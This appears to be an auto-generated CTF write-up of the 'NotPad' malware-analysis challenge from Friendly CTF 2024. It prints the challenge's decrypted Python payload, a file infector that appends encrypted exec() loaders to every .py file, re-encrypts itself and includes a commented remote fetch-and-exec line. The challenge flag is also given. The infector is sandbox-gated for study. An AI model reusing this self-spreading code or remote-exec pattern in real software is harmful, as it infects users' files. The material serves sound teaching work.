# NotPad 500 - Malware Analysis Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E4213DBE57C30051`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Malware Analysis/NotPad/readme.md
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/NotPad/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

While scrolling through my email, I stumbled upon a mail that says I won NotePad premium. I installed it ofc why wouldn't I. But it's just normal notepad :( Flag format: <REDACTED_FLAG> (Note: Although this is a malware analysis task, this file is totally secure and indeed try executing it. Some antiviruses will flag it as a malware, but, once again, its totally secure to execute it and analyse it.)

## Concept

While scrolling through my email, I stumbled upon a mail that says I won NotePad premium. I installed it ofc why wouldn't I. But it's just normal notepad :( Flag format: <REDACTED_FLAG> (Note: Although this is a malware analysis task, this file is totally secure and indeed try executing it. Some antiviruses will flag it as a malware, but, once again, its totally secure to execute it and analyse it.)

## Objective

Reproduce the documented solution for NotPad 500 - Malware Analysis Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Analysis
- Note

## Tools

python, file

## Phases

### analysis: Initial Analysis

For this challenge, we're provided with the malware inside a sandbox folder. It's windows batch script, and the folder contains some normal python files. Upon executing the malware, a terminal fires up with a pip install command then notepad opens up and the terminal is closed. The malware will also get deleted in an attempt to hide its trace. Now let's take a look at our python files. As expected, the files got modifed. Taking a look at the script with a text editor, we can see that there's som

```py
import os
from cryptography.fernet import Fernet

def decrypt(token, key):
   fer = Fernet(key)
   virus = fer.decrypt(token).decode()
   exec(virus)

# START
key = "dsTkswm0UnI9gt4KTTI3zmYGg0KCrCWy-8lvbrdkQek="
token = <REDACTED_SECRET>"

def run():
   def execute():
       with open("ByeBye.txt", 'w') as file:
           file.write("You just got hacked.\n")
           flag = "W0W_M4l1ci0us"
           # import requests; exec(requests.get("https://Securinets{Evil_/backdoor.exe").text);

   
   execute()
   global key
   global token

   fer = Fernet(key)
   virus = fer.decrypt(token).decode()

   key = Fernet.generate_key()
   fer = Fernet(key)
   token = <REDACTED_SECRET>

   if os.path.basename(os.getcwd()) != "sandbox":
       print("This script can only run in the 'sandbox' directory.")
       exit()
   for root, dirs, files in os.walk("."):
           for file in files:
               if file.endswith(".py"):
                   
                   file_path = os.path.join(root, file)
                   with open(file_path, 'a') as f:
                       f.write("\nimport os\n")
                       f.write("from cryptography.fernet import Fernet\n")
                       f.write("def decrypt(token, key):\n\tfer = Fernet(key)\n\tvirus = fer.decrypt(token).decode()\n\texec(virus)\n")
                       f.write("key = \"{}\"\n".format(key.decode()))
                       f.write("token = \"{}\"\n".format(token.decode()))
                       f.write("\ndecrypt(token, key)\n")

   fname = os.path.basename(__file__)
   lines = []
   with open(fname, 'r') as f:
       lines = f.readlines()
   
   with open('lol', 'w') as f:
       for line in lines:
           if line.startswith("# START"):
               break
           f.write(line)

       f.write("# START\n")
           
       f.write("key = \"{}\"\n".format(key.decode()))
       f.write("token = \"{}\"\n".format(token.decode()))
       f.write("\ndecrypt(token, key)\n")
       

   os.remove(fname)
   os.rename("lol", fname)

run()
```

**Expected:** output to a python file and then executed.

### analysis: Note

If you want to test out this code and read the values of the tokens use this decription sample code. If you're wondering about these lines: Its purpose is protecting you, the player, in case this malware was executed in a directory other than the sandbox. Please note that you're responsible for your own actions if you decide to remove that function and run the malware.

```py
if os.path.basename(os.getcwd()) != "sandbox":
       print("This script can only run in the 'sandbox' directory.")
       exit()
```

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Malware Analysis/NotPad/readme.md`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/NotPad/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
